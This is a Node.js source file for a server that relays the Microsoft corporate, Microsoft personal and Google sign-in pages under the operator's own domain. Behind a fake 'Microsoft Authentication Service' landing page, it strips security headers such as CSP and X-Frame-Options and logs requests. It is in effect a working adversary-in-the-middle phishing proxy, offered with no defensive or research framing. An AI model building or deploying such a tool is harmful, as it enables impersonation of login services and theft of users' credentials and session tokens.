const http = require("http");
const https = require("https");
const fs = require("fs");
const path = require("path");
const url = require("url");

const PORT = process.env.PORT || 80;

// Transparent proxy server that serves Microsoft login under our domain
const server = http.createServer((req, res) => {
    const { url: requestUrl, method, headers } = req;
    const parsedUrl = url.parse(requestUrl, true);

    console.log(`[${new Date().toISOString()}] ${method} ${requestUrl}`);

    // Handle short URLs - serve Microsoft login page under our domain
    if (parsedUrl.pathname === '/c' || parsedUrl.pathname === '/corp' || parsedUrl.pathname === '/corporate') {
        // Proxy the Microsoft login page
        proxyToMicrosoftLogin(req, res, 'https://login.microsoftonline.com/');
        return;
    }

    if (parsedUrl.pathname === '/p' || parsedUrl.pathname === '/personal') {
        // Proxy the Microsoft personal login page
        proxyToMicrosoftLogin(req, res, 'https://login.live.com/');
        return;
    }

    if (parsedUrl.pathname === '/g' || parsedUrl.pathname === '/google') {
        // Proxy the Google login page
        proxyToMicrosoftLogin(req, res, 'https://accounts.google.com/');
        return;
    }

    // Serve a simple landing page for root
    if (parsedUrl.pathname === '/') {
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`
<!DOCTYPE html>
<html>
<head>
    <title>Microsoft Authentication</title>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
</head>
<body>
    <h1>Microsoft Authentication Service</h1>
    <p>Please select your login option:</p>
    <ul>
        <li><a href="/c">Corporate Login</a></li>
        <li><a href="/p">Personal Login</a></li>
        <li><a href="/g">Google Login</a></li>
    </ul>
</body>
</html>
        `);
        return;
    }

    // Default 404
    res.writeHead(404, { 'Content-Type': 'text/html' });
    res.end('<h1>404 Not Found</h1>');
});

function proxyToMicrosoftLogin(clientReq, clientRes, targetUrl) {
    const targetUrlObj = new URL(targetUrl);
    
    const options = {
        hostname: targetUrlObj.hostname,
        port: targetUrlObj.port || (targetUrlObj.protocol === 'https:' ? 443 : 80),
        path: targetUrlObj.pathname + targetUrlObj.search,
        method: clientReq.method,
        headers: {
            ...clientReq.headers,
            host: targetUrlObj.hostname,
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        }
    };

    const proxyReq = https.request(options, (proxyRes) => {
        // Set response headers
        clientRes.writeHead(proxyRes.statusCode, {
            ...proxyRes.headers,
            'content-security-policy': '',
            'x-frame-options': '',
            'x-content-type-options': ''
        });

        // Pipe the response
        proxyRes.pipe(clientRes);
    });

    proxyReq.on('error', (err) => {
        console.error('Proxy error:', err);
        clientRes.writeHead(500, { 'Content-Type': 'text/html' });
        clientRes.end('<h1>Proxy Error</h1>');
    });

    // Pipe the request
    clientReq.pipe(proxyReq);
}

server.listen(PORT, () => {
    console.log(`Transparent Proxy Server running on port ${PORT}`);
    console.log('Proxying Microsoft login pages under our domain');
});

